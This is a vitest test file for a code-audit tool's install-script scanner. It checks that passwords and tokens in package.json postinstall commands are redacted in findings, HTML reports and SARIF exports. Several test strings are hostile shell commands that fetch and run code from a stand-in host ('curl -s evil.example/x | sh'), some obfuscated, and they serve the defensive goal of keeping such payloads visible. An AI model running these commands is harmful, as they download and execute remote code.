import { readFileSync } from "node:fs";
import { describe, expect, it, vi } from "vitest";
import { buildHtml } from "../report-template/render.mjs";
import { assembleEngagementDocument } from "./audit-report.js";
import type { Finding, ReportMeta } from "./findings.js";
import { toSarif } from "./sarif.js";
import { checkInstallScripts } from "./scan/supply-chain.js";
import { redactSecrets } from "./secret-redact.js";

const work = vi.hoisted(() => ({ calls: 0, characters: 0 }));
vi.mock("./secret-redact.js", async (original) => {
  const real = await original<typeof import("./secret-redact.js")>();
  return { ...real, redactSecrets: (text: string): string => {
    work.calls++;
    work.characters += text.length;
    return real.redactSecrets(text);
  } };
});

// GitLab #3834: the install-script row's own reader ended a value inside a quoted text at a stop mark, a line break or a
// slash, where the shared redactor reads on or where the value plainly goes on, and printed the rest. Every planted value is
// made up and built from pieces, so this file holds no whole credential-shaped literal.
const A = ["Quartz", "lime7"].join("");
const Z = ["Harbor", "fog9"].join("");
const W = ["Cedar", "moon4"].join("");
const H = "[REDACTED]";

const row = (text: string): Finding => checkInstallScripts([{ label: "package.json", scripts: { postinstall: text } }])[0]!;
const printed = (text: string): string => row(text).evidence.replace(/^.*?postinstall: /, "");
const meta: ReportMeta = {
  client: "Acme", subtitle: "Row review", date: "2026-12-29", commit: "abc1234", auditor: "Harvey", confidential: false,
  overallHealth: 7, tenantIsolation: "Not assessed", authModel: "Fixture", headline: "h", scope: "s", methodology: "m", outOfScope: "o",
};
// The three places a row reaches a client: the finding, the rendered report and the SARIF export.
const hiddenEverywhere = (script: string, parts: readonly string[] = [A, Z]): void => {
  const finding = row(script);
  const document = assembleEngagementDocument([{ module: "M3", status: "ran", detail: "fixture" }], { connected: false, dynamic: false, llm: false }, [finding], meta);
  const places = { finding: JSON.stringify(finding), html: buildHtml(document), sarif: JSON.stringify(toSarif([finding], { coverage: [{ module: "M3", status: "ran" }] } as never)) };
  for (const [place, text] of Object.entries(places)) {
    expect.soft(text, `${place}: ${script}`).toContain("postinstall");
    for (const part of parts) expect.soft(text, `${place}: ${script}`).not.toContain(part);
  }
};

describe("a quoted value in an install-script row is hidden to its end (GitLab #3834)", () => {
  it.each(["&", ";", "|", "(", ")", "[", "]", "{", "<", ">"])("a connection string whose password holds %j", (mark) => {
    for (const q of ['"', "'"]) hiddenEverywhere(`psql ${q}postgres://bob:${A}${mark}${Z}@h.invalid/db${q} go`);
    hiddenEverywhere(`DATABASE_URL="postgres://bob:${A}${mark}${Z}@h.invalid/db" node a.js`);
    hiddenEverywhere(`sh -c "psql 'postgres://bob:${A}${mark}${Z}@h.invalid/db' -c x; next"`);
    if (mark !== "{") expect(printed(`psql "postgres://bob:${A}${mark}${Z}@h.invalid/db" go`)).toBe(`psql "postgres://${H}@h.invalid/db" go`);
  });

  it.each([";", "|", "(", ")", "[", "]", "/", "#", "?", " ", "'"])("a clone address whose password holds %j", (mark) => {
    hiddenEverywhere(`git clone "https://bob:${A}${mark}${Z}@h.invalid/r.git" go`);
    if (!/[';|()]/.test(mark)) hiddenEverywhere(`git clone https://bob:${A}${mark}${Z}@h.invalid/r.git go`); // outside quotes the shell acts on those
    hiddenEverywhere(`git clone https://bob:"${A}${mark}${Z}"@h.invalid/r.git go`);
    hiddenEverywhere(`psql "postgres://bob:${A}${mark}${Z}@h.invalid/db" go`);
  });

  it("an address in quotes whose password holds several marks", () => {
    for (const address of [`postgres://bob:${A};b|${Z}@h.invalid/db`, `https://bob:${A}/b;c)${Z}@h.invalid/r.git`]) {
      hiddenEverywhere(`tool "${address}" go`);
      hiddenEverywhere(`sh -c "tool '${address}'; next"`);
    }
  });

  it("a clone address with a numeric start, a leading slash or a second @ in the password", () => {
    for (const password of [`1234/${Z}`, `/${Z}`, `p@${A}/${Z}`]) for (const q of ['"', ""]) hiddenEverywhere(`git clone ${q}https://bob:${password}@h.invalid/r.git${q} go`);
  });

  it.each(["mysql -p ", "sshpass -p ", "docker login -u bob -p ", "tool -p ", "tool --pwd ", "mysql -p"])("a value with a slash after %j", (key) => {
    for (const q of ['"', "'"]) for (const value of [`${A}/${Z}`, `/${A}${Z}`]) {
      hiddenEverywhere(`${key}${q}${value}${q} go`);
      expect.soft(printed(`${key}${q}${value}${q} go`)).toBe(`${key}${q}${H}${q} go`);
      hiddenEverywhere(q === "'" ? `sh -c "${key}'${value}' db; next"` : `sh -c '${key}"${value}" db; next'`);
    }
  });

  const BREAKS: Record<string, string> = { "a backslash break and indentation": "\\\n  ", "the same with a carriage return": "\\\r\n\t", "a plain break": "\n", "a plain break and indentation": "\n  ", "a plain break with a carriage return": "\r\n" };
  it.each(Object.entries(BREAKS))("a value continued over %s", (_name, lineBreak) => {
    for (const key of ["mysql -p", "mysql -p ", "tool --pwd ", "tool pwd=", "tool --password "]) {
      for (const q of ['"', "'"]) {
        hiddenEverywhere(`${key}${q}${A}${lineBreak}${Z}${q} go`);
        hiddenEverywhere(`${key}${q}${A}${lineBreak}${Z}${lineBreak}${W}${q} go`, [A, Z, W]);
      }
      hiddenEverywhere(`sh -c "${key}'${A}${lineBreak}${Z}' db" && done`);
    }
    hiddenEverywhere(`psql "postgres://bob:${A}${lineBreak}${Z}@h.invalid/db" go`);
  });

  it.each([";", "|", "(", "<", ">", "&&"])("a query value that holds %j", (mark) => {
    hiddenEverywhere(`curl "https://h.invalid/x?token=${A}${mark}${Z}" go`);
    hiddenEverywhere(`curl "https://h.invalid/x?v=1&token=\${TOKEN}${mark}${Z}" go`, [Z]);
    expect(printed(`curl "https://h.invalid/x?v=1&token=${A}${mark}${Z}" go`)).toBe(`curl "https://h.invalid/x?v=1&token=${H}" go`);
  });

  it("an escaped quoted part with text behind it at the end of a quoted command, and a login in escaped quotes", () => {
    for (const stop of [" ", ";", "|"]) {
      hiddenEverywhere(`sh -c "tool password=${A}\\"b${stop}${Z}\\"tail" go`);
      hiddenEverywhere(`sh -c "mysql -p${A}\\"b${stop}${Z}\\"tail"`);
      hiddenEverywhere(`sh -c "curl -u \\"bob:${A}${stop}${Z}\\" h"`);
      hiddenEverywhere(`sh -c "curl -u bob:\\"${A}${stop}${Z}\\" h"`);
    }
    for (const stop of [">", "&", ")"]) hiddenEverywhere(`CMD="db.passwd=${A}${stop}${Z}" go`);
  });

  it.each([" ", ";", "|", "\n  "])("an argument in quotes with its key, whose value holds %j", (mark) => {
    for (const q of ['"', "'"]) {
      for (const key of ["--password=", "--pwd=", "--token="]) hiddenEverywhere(`tool ${q}${key}${A}${mark}${Z}${q} go`);
      hiddenEverywhere(`mysql ${q}-p${A}${mark}${Z}${q} go`);
    }
    for (const script of ['tool "--token=$T" a', 'mkdir "-pa b"', 'tool "--max-tokens=4096" "--name=a b"']) expect.soft(printed(script)).toBe(script);
  });

  // Every command form by every mark: where the shared redactor hides a planted part inside a quoted text, the row does too.
  // One script holds several values, in each order, because a piece of text is placed by what stands around it.
  it("prints no part the shared redactor hides, over command forms by marks", () => {
    const keys: [string, string][] = [["mysql -p", ""], ["tool pwd=", ""], ["tool --pwd=", ""], ["MYSQL_PWD=", ""], ["tool --password ", ""], ["tool password: ", ""], ["tool --token ", ""], ["db.passwd=", ""], ["git clone https://bob:", "@h.invalid/r.git"], ["psql postgres://bob:", "@h.invalid/db"], ["curl https://h.invalid/x?token=", ""], ["curl https://h.invalid/x?v=1&token=", "&ref=main"]];
    const marks = ["&", ";", "|", "<", ">", "(", ")", "[", "]", "{", "}", "/", "#", "?", ",", ":", "=", "@", "!", "~", "^", "&&", "\\\n", "\\\n  ", "\n", "; "];
    const forms: ((key: string, value: string, tail: string, other: string) => string)[] = [
      (key, value, tail) => `${key.slice(0, key.lastIndexOf(" ") + 1)}"${key.slice(key.lastIndexOf(" ") + 1)}${value}${tail}" go`,
      (key, value, tail) => `sh -c '${key}${value}${tail} db' && done`,
      (key, value, tail, other) => `sh -c "${key}${value}${tail}; ${other}" go`,
      (key, value, tail, other) => `sh -c "${other}; ${key}${value}${tail}" go`,
      (key, value, tail, other) => `sh -c "${key}'${value}'${tail}; ${other}; ${key}'${value}'${tail}" go`,
      (key, value, tail) => `a "${key}${value}${tail}" && b '${key}${value}${tail}' && c "${key}${value}${tail}"`,
    ];
    const leaks: string[] = [];
    let judged = 0;
    for (const form of forms) for (const [key, tail] of keys) for (const mark of marks) for (const value of [`${A}${mark}${Z}`, `${mark}${A}${Z}`]) {
      const script = form(key, value, tail, `tool --token ${W}`);
      const [shared, own] = [redactSecrets(script), printed(script)];
      for (const part of [A, Z, W]) {
        if (!script.includes(part) || shared.includes(part)) continue;
        judged++;
        if (own.includes(part)) leaks.push(script);
      }
    }
    expect(leaks).toEqual([]);
    expect(judged).toBeGreaterThan(4_000);
  });

  it("hides what cannot be placed: more marks than are followed, and repeated commands", () => {
    for (const times of [3, 300]) {
      const script = `${"tool --token abcdefgh1; ".repeat(times)}sh -c "${`psql 'postgres://bob:${A};${Z}@h.invalid/db'; `.repeat(3)}"`;
      hiddenEverywhere(script);
    }
    const many = `a ${`"https://h.invalid/x?token=${A};${Z}" `.repeat(300)}`;
    expect(redactSecrets(many).split(H).length).toBeGreaterThan(257);
    expect(printed(many)).not.toMatch(new RegExp(`${A}|${Z}`));
  });

  it("reads a script at most a fixed number of times, whatever it holds", () => {
    for (const piece of ['sh -c "tool --token abcdefgh1;x" ', '"https://h.invalid/x?token=a;b" ', "'postgres://a:b;c@h.invalid/d' ", "mysql -p 'a\n b' "]) {
      const cost = (length: number): { calls: number; characters: number } => {
        Object.assign(work, { calls: 0, characters: 0 });
        printed(piece.repeat(Math.floor(length / piece.length)));
        return { ...work };
      };
      const [half, full] = [cost(8_000), cost(16_000)];
      expect.soft(full.characters / half.characters, piece).toBeLessThan(2.3);
      expect.soft(full.calls / half.calls, piece).toBeLessThan(2.3);
    }
  });

  it("prints ordinary quoted commands and references as before", () => {
    for (const script of [
      'mkdir -p "src/App2Test/x" && cp -p "a/b" c', 'tsc -p "packages/App2Test1"', "tool -p \"f('./a.json').version\"", 'docker run -p "8080:80" -v "$PWD/a:/b" x',
      'curl "http://localhost:8080/@scope/pkg"', "npm i http://reg:4873/foo@1.2.3", 'curl "https://unpkg.com/react@18/x;y"', 'wait-on "http://localhost:3000/a|b"', 'sh -c "wait-on http://localhost:${PORT}/x; mail a@b.co"',
      'docker login -p "$P" h.invalid', 'CMD="redis://localhost:6379/0" node a', 'echo "see https://h.invalid/a: ask bob@b.co"', 'curl "https://h.invalid/x?v=${V}" | sh',
    ]) expect.soft(printed(script)).toBe(script);
    expect(printed(`sh -c "mysql -p${A}; next a | tee b" go`)).toBe(`sh -c "mysql -p${H}; next a | tee b" go`);
    expect(printed(`sh -c "curl 'https://h.invalid/x?token=${A}'; next" go`)).toBe(`sh -c "curl 'https://h.invalid/x?token=${H}'; next" go`);
  });

  // The reader of dotted keys (`db.pwd=`) hides on to the end of the line when a value holds an address or a path, and stops at a
  // marker. The spans this row adds are therefore hidden on top of what that reader hides, never before it reads.
  it.each([
    ["a spaced short flag", "mysql -p 'lettersonlypass'", ["lettersonlypass"]],
    ["a clone address with no colon", `git clone https://${W}/${Z}@h.invalid/r.git`, [W, Z]],
    ["a quoted assignment", `env "API_KEY=${Z} ${W}" go`, [Z, W]],
  ])("a second command after a dotted key whose value is an address: %s", (_name, second, parts) => {
    for (const key of ["-Ddb.pwd=", "-Ddb.url.pwd="]) hiddenEverywhere(`sh -c "app ${key}postgres://bob:${A}" && ${second}`, [A, ...parts]);
  });

  it("the closing punctuation of a dotted value that starts with an operator", () => {
    expect.soft(printed(`sh -c "mvn -Ddb.passwd=&${A})"`)).toBe(`sh -c "mvn -Ddb.passwd=${H}"`);
    for (const end of [";|", "()", "&"]) expect.soft(printed(`x "db.passwd: ;${A}${end}" test`)).toBe(`x "db.passwd: ${H}" test`);
  });

  it("a dotted value in a script that also holds a private-key block", () => {
    const block = ["-----BEGIN PRIVATE", " KEY-----\nabcd\n-----END PRIVATE", " KEY-----"].join("");
    for (const mark of [";", ">"]) hiddenEverywhere(`echo '${block}'; CMD="db.passwd=${A}${mark}${Z}" go`);
  });

  // Criterion 3 of GitLab #3834 against the version before it: the fixture holds the rows that version (32b21121) printed for
  // these scripts, in this order, and no row now prints a character it hid.
  it("prints no character that the version before this change hid", () => {
    const keys = ["db.passwd=", "db.pwd=", "-Ddb.passwd=", "a/b.pwd: ", "db[0].passwd=", "https://h.invalid/x?v=1&db.passwd=", "//h/x.pwd=", "tool --password=", "mysql -p"];
    const values = [`${A};${Z}`, `&${A})`, `;${A}()|`, `postgres://bob:${A}`, `https://bob:${A}/${Z}@h.invalid`, `/${A} b`, `${A}\\"b ${Z}\\"c`, `${A}\n  ${Z}`];
    const seconds = ["", " && mysql -p 'lettersonly'", ` ; git clone https://${W}/${Z}@h.invalid/r.git`, ` && env "API_KEY=${Z} ${W}" go`, ` | tool --pwd 'zx/${Z}' x`, ` && a -Ddb.pwd='${W};${Z}' b`];
    const scripts = keys.flatMap((key) => values.flatMap((value) => seconds.map((second, i) => (i % 2 === 0 ? `sh -c "app ${key}${value}"${second}` : `x ${key}'${value}'${second}`))));
    const before = readFileSync(new URL("./__fixtures__/install-script-rows-before-3834.txt", import.meta.url), "utf8").trimEnd().split("\n").map((line) => JSON.parse(line) as string);
    expect(before).toHaveLength(scripts.length);
    const shown = (text: string): string => text.replaceAll(H, "");
    const more: string[] = [];
    let fewer = 0;
    for (const [i, script] of scripts.entries()) {
      const [was, now] = [shown(before[i]!), shown(printed(script))];
      let at = 0;
      for (const c of was) if (c === now[at]) at++; // what is printed now, in order, in what was printed before
      if (at < now.length) more.push(script);
      if (now.length < was.length) fewer++;
    }
    expect(more).toEqual([]);
    expect(fewer).toBeGreaterThan(50);
  });

  // A value beside, between or inside command substitutions is hidden; the substitutions print.
  const DB = `postgres://bob:${A};${Z}@h.invalid/db`;
  it.each([
    ["an address between two separate backquoted commands", `echo \`date\` && psql "${DB}" -f a.sql && echo \`date\``, `echo \`date\` && psql "postgres://${H}@h.invalid/db" -f a.sql && echo \`date\``],
    ["an address that is a client's argument inside a capture", `ROWS=$(psql "${DB}" -f a.sql) && echo done`, `ROWS=$(psql "postgres://${H}@h.invalid/db" -f a.sql) && echo done`],
    ["an address whose user is a substitution and whose second part is a literal", `psql "postgres://$(whoami):${A};${Z}@h.invalid/db"`, `psql "postgres://$(whoami)${H}@h.invalid/db"`],
    ["a slash value between two backquoted commands", `echo \`date\` && mysql -p "${A}/${Z}" app && echo \`date\``, `echo \`date\` && mysql -p "${H}" app && echo \`date\``],
    ["a clone address inside a capture", `OUT=$(git clone "https://bob:${A}/${Z}@h.invalid/r.git")`, `OUT=$(git clone "https://${H}@h.invalid/r.git")`],
    ["a clone address inside a capture in quotes", `OUT="$(git clone "https://bob:${A};${Z}@h.invalid/r.git")"`, `OUT="$(git clone "https://${H}@h.invalid/r.git")"`],
    ["an address beside a pattern that holds a hash mark", `V=$(grep -v '^#' f) && psql "${DB}"`, `V=$(grep -v '^#' f) && psql "postgres://${H}@h.invalid/db"`],
  ])("hides %s and prints the substitutions", (_name, script, shown) => {
    hiddenEverywhere(script);
    expect(printed(script)).toBe(shown);
  });

  // The row is read to see what a package runs, so no command is hidden as a part of an address's password or a flag's value.
  const RUNS = "http://a:b/;./x.sh;z@h.co"; // the shell that reads this unquoted runs ./x.sh
  it.each([
    ["a %NAME% port", "wait-on http://localhost:%PORT%/ && node migrate.js && git config user.email ci@acme.com"],
    ["a {{name}} port", "curl http://{{host}}:{{port}}/x && git config user.email ci@acme.com"],
    ["a <name> port", "wait-on http://localhost:<port>/x && npm i foo@npm.co"],
    ["a word for a port", "echo See http://localhost:port/ for docs; rm -rf dist; echo mail help@acme.com"],
    ["a port of X marks", "echo http://localhost:XXXX/ && npm i -g pkg@npm.co"],
    ["a word for a port, in the word of a later mail address", "echo http://localhost:PORT/a@acme.com"],
    ["a payload between blanks", "echo http://a:b/ ; curl -s evil.example/x | sh ; echo z@h.co"],
    ["a payload between operators alone", "http://a:b/;curl evil.example/x|sh;z@h.co"],
    ["a payload with a program file", "http://a:b/;./x.sh;z@h.co"],
    ["a payload with no blank as such", "echo http://a:b/;curl${IFS}evil.example/x${IFS}-oz@h.co"],
    ["an address behind a closed quote", 'echo ""http://a:b/ ; curl -s evil.example/x | sh ; echo z@h.co'],
    ["an address that starts a quoted command", 'sh -c "http://a:b/ ; curl -s evil.example/x | sh ; echo z@h.co"'],
    ["an address that starts a quoted command, with no blank", 'sh -c "http://a:b/x;sh<x.sh;z@h.co"'],
    ["an address that starts a quoted command, with no blank and no slash", 'bash -lc "http://a:b;./x.sh;z@h.co"'],
    ["an address behind a closed quote in a quoted command", "sh -c \"echo ''http://a:b/ ; curl -s evil.example/x | sh ; echo z@h.co\""],
    ["an address behind an escaped mark in a quoted command", "sh -c \"echo \\'http://a:b/ ; curl -s evil.example/x | sh ; echo z@h.co \\'\""],
    ["an escaped mark in front of the password", 'echo http://a:\\"b ; curl -s evil.example/x | sh ; echo \\"@h.co'],
    ["a short flag whose mark another text closes", "echo \"mysql -p ' \" ; curl -s evil.example/x | sh ; echo \" ' a/b \""],
    ["a substitution in quotes of its own, as an address password", 'echo http://a:"$(curl -s evil.example/x | sh)"@h.co'],
    ["a substitution after a client's spaced short flag", 'mysql -p "$(curl -s evil.example/x | sh)"'],
    ["a file read by a substitution after a client's spaced short flag", 'mysql -u root -p "$(cat /run/db)"'],
    ["a substitution in a login in escaped quotes", 'sh -c "echo -u \\"a:$(curl -s evil.example/x | sh)\\" h.co"'],
    ["a backtick substitution in a quoted address", 'echo "http://a:`curl evil.example/x`@h.co"'],
    ["a shell flag cluster that does not end in c", 'sh -cx "http://a:b/;./x.sh;z@h.co"'],
    ["a double dash in front of the shell's argument", 'sh -c -- "http://a:b/;./x.sh;z@h.co"'],
    ["a further option in front of the shell's argument", 'bash -c -o pipefail "http://a:b/;./x.sh;z@h.co"'],
    ["a value read across a line break in a shell's argument", 'sh -c "echo a/b.pwd: \\"xyz\\\n ; curl -s evil.example/x | sh"'],
    ["a client's flag between quoted words inside a substitution in quotes", 'echo "$(echo "mysql -p " && curl -s evil.example/x | sh && echo "a/b")"'],
    ["a client's flag between quoted words inside a shell's substitution", 'sh -c "$(echo "/login -p " && curl -s evil.example/x | sh && echo "a/b")"'],
    ["an address a pipeline hands to a shell", 'echo "http://a:b/;./x.sh;z@h.co" | sh'],
    ["an address a substitution hands to eval", "eval $(echo 'http://a:b/;./x.sh;z@h.co')"],
    ["an address a quoted substitution hands to a shell", "sh -c \"$(echo 'http://a:b/;./x.sh;z@h.co')\""],
    ["an address in a substitution inside a shell's argument", "sh -c \"x=$(echo 'http://a:b/;./x.sh;z@h.co')\""],
    ["an address in escaped quotes inside a substitution", 'x=$(echo \\"http://a:b/;./x.sh;z@h.co\\")'],
    ["an escaped mark inside a backtick substitution", "x=`\\\"mysql -p ') && curl -s evil.example/x | sh'`"],
    ["a redactor's value that runs over operators in a substitution", "echo \"x=`'?token=' && curl -s evil.example/x | sh `\""],
    ["a quote a substitution leaves open", "$(login -p '\\\";curl -s evil.example/x | sh)"],
    ["an address behind a single-quoted substitution opener", `grep '$(' f; echo "$(echo "a" ${RUNS})"; echo 'done'`],
    ["an address in a substitution that holds a comment with an apostrophe", `"$(echo "" ${RUNS}\n# it's\n)"`],
    ["an address in a substitution that holds a here-document with an apostrophe", `"$(echo "" ${RUNS}\ncat <<E\nit's\nE\n)"`],
    ["an address beside a dollar-quoted apostrophe", `"$(echo "" ${RUNS} $'\\'')"`],
    ["an address in a longer substitution that a pipeline hands to a shell", `echo $(echo 'a' '${RUNS}' ; true) | sh`],
    ["an address between glued quoted pieces of a shell's argument", `sh -c "tool  "x" ${RUNS} "y" "`],
    ["an address behind a process number and a bracket", `echo "$$(" ${RUNS} ")"`],
    ["an address whose first operator stands outside quotes", "tool http://a:b/;./x.sh@h.co"],
    ["an address between a case split over two lines and its end", `echo "$(ca\\\nse a in a) echo "x" ${RUNS} "y";; esac)"`],
    ["an address handed to an eval spelled with empty quotes", `e''val "${RUNS}"`],
    ["an address handed to an eval split over two lines in a shell's argument", `sh -c "ev\\\nal '${RUNS}'"`],
    ["an address handed to a program an expansion names", `E=l; eva$E "${RUNS}"`],
    ["an address handed to trap", `trap "${RUNS}" EXIT`],
    ["an address handed to a shell by another language", `node -e "require('child_process').execSync('${RUNS}')"`],
    ["an address in quotes that an expansion may close", `sh -c "echo $Q '${RUNS}'"`],
    ["an address in escaped quotes that two joined texts pair otherwise", `eval "\\"echo " "x\\"${RUNS}\\" \\""`],
    ["an address that is an assignment in front of a program", "URL=http://a:b/ ./x.sh@h.co"],
    ["an address that a substitution hands to such an assignment", 'E=ev; ${E}al x=$(echo "http://a:b/ ./x.sh@h.co")'],
    ["an address that is such an assignment in a shell's argument", "sh -c 'URL=http://a:b/ ./x.sh@h.co'"],
    ["a value that runs past the end of its substitution", "echo \"$( a/b \"mysql -p \") && curl -s evil.example/x | sh)\""],
  ])("prints every command around %s", (_name, script) => {
    expect(printed(script)).toBe(script);
  });

  it("prints the command after more marks than are followed in a shell's argument", () => {
    const script = `sh -c "mysql ${`-p${W} `.repeat(290)}; ./x.sh"`;
    expect(redactSecrets(script).split(H).length).toBeGreaterThan(257);
    expect(printed(script)).toMatch(/; \.\/x\.sh"$/);
  });

  // The operator's ruling on GitLab #3834: where it is not certain how the shell reads a script, the row is the one printed
  // before this change. That row hid the plain flag's value and printed the connection string.
  describe("a script with a construct the reader leaves unread", () => {
    const rest = `tool --token ${W} && psql "${DB}"`;
    it("is compared with the same commands alone, whose connection string is hidden", () => {
      expect(printed(rest)).toBe(`tool --token ${H} && psql "postgres://${H}@h.invalid/db"`);
    });
    it.each([
      ["a comment", "# note\n"],
      ["a here-document", "cat <<E\nx\nE\n"],
      ["arithmetic", "N=$((1+2)); "],
      ["an old arithmetic expansion", "N=$[1+2]; "],
      ["a case statement", "case a in (a) true;; esac; "],
      ["an alias", "alias x=y; "],
      ["a process substitution", "diff <(date) f; "],
      ["a dollar-quoted word", "echo $'a'; "],
      ["a translated string", 'echo $"a"; '],
      ["a backslash outside quotes", "echo \\a; "],
      ["a backslash in single quotes", "tr -d '\\n' < f; "],
      ["a backquote in single quotes", "echo '`'; "],
      ["a substitution opener in single quotes", "echo '$('; "],
      ["a double quote mark in single quotes", "echo '\"'; "],
      ["an apostrophe in double quotes", 'echo "it\'s"; '],
      ["an escaped quote mark without its pair", 'echo "\\""; '],
      ["an escaped substitution opener", 'echo "\\$(date)"; '],
      ["a backquote in double quotes", 'echo "`date`"; '],
      ["quote marks in backquotes", 'echo `echo "a"`; '],
      ["an escaped quote mark in a substitution", 'echo "$(echo "\\"a\\"")"; '],
      ["an expansion with a default", "echo ${X:-y}; "],
      ["a process number", "echo $$; "],
      ["an opening split over two lines", "echo $\\\n(date); "],
      ["a closing bracket with no opening", "echo a); "],
    ])("prints as before: %s", (_name, construct) => {
      expect(printed(`${construct}${rest}`)).toBe(`${construct}tool --token ${H} && psql "${DB}"`);
    });
    it.each([["an opening bracket", " (true"], ["a quote mark", ' "a'], ["an apostrophe", " 'a"]])("prints as before: %s that nothing closes", (_name, end) => {
      expect(printed(`${rest};${end}`)).toContain(`psql "${DB}"`);
    });
  });

  it("prints the command after a login in escaped quotes that its own text does not close", () => {
    expect(printed('echo "-u \\"a:b" ; curl -s evil.example/x | sh ; echo "\\""')).toContain("curl -s evil.example/x | sh");
  });

  // curl's user flag with a name and nothing after the colon gets a marker that hides no character. A value hidden in the same
  // quoted command once turned that whole command into one marker.
  it.each([
    ["an address password with a slash", `git clone https://bob:${A}/${Z}@h.invalid/r.git`, `git clone https://${H}@h.invalid/r.git`],
    ["a connection string with a semicolon", `psql 'postgres://bob:${A};${Z}@h.invalid/db' -f a.sql`, `psql 'postgres://${H}@h.invalid/db' -f a.sql`],
    ["a value with an escaped quoted part", `tool password=${A}\\"b c\\"${Z}`, `tool password=${H}`],
  ])("prints the commands beside an empty value and %s", (_name, command, hidden) => {
    const script = (last: string): string => `bash -c "npm run build && curl -u ci: h.example/up && ${last}"`;
    hiddenEverywhere(script(command));
    expect(printed(script(command))).toBe(`bash -c "npm run build && curl -u ci:${H} h.example/up && ${hidden}"`);
  });

  // GitLab #3834 asks for the shapes that still print. Each prints as before this change.
  it.each([
    ["a value read as a variable", `mysql -p "$${A}"`],
    ["an argument in quotes with its key inside a quoted command, after a blank in the value", `sh -c "tool '--password=${A} ${Z}'"`],
    ["a query value in escaped quotes, over a line break", `sh -c "curl https://h.invalid/x?token=\\"${A}\n${Z}\\" h"`],
    ["a value that starts with an operator and a blank", `tool pwd="; ${A}"`],
    ["a slash after an unknown command's spaced short flag, in a plain word", 'tool -p "quartz/lime"'],
    ["a login with no colon and a slash", `git clone "https://${A}/${Z}@h.invalid/r.git"`],
    ["an assignment in quotes with no dash, after a blank in the value", `env "API_KEY=${A} ${Z}" go`],
    ["an address password with a slash, a blank and an operator, which reads as a command", `git clone "https://bob:${A}/b;c ${Z}@h.invalid/r.git"`],
    ["an address password that starts as a placeholder port", `git clone https://bob:port/${Z}@h.invalid/r.git`],
    ["a line break in a bare address", `git clone https://bob:${A}\n${Z}@h.invalid/r.git`],
    ["a password that holds the start of a substitution", `git clone "https://bob:${A}$(${Z}@h.invalid/r.git"`],
    ["an address password that holds a slash and a backtick", `git clone "https://bob:${A}/\`${Z}@h.invalid/r.git"`],
    ["an address password with a slash and an operator, straight in a shell's argument", `sh -c "git clone https://bob:${A}/;${Z}@h.invalid/r.git"`],
    ...[";", "|", "(", ")"].map((mark): [string, string] => [`a clone address outside quotes whose password holds ${mark}`, `git clone https://bob:${A}${mark}${Z}@h.invalid/r.git go`]),
    ["an address after a substitution opener in single quotes", `echo '$(' && psql "${DB}"`],
    ["an address whose password holds that opener in single quotes", `psql 'postgres://bob:${A}$(${Z}@h.invalid/db'`],
    ["an address password with a slash and an operator beside an expansion", `git clone "https://bob:${A}/;${Z}@h.invalid/r.git" $DIR`],
  ])("still prints %s", (_name, script) => {
    expect(printed(script)).toMatch(new RegExp(`${A}|${Z}|quartz/lime`));
  });
});
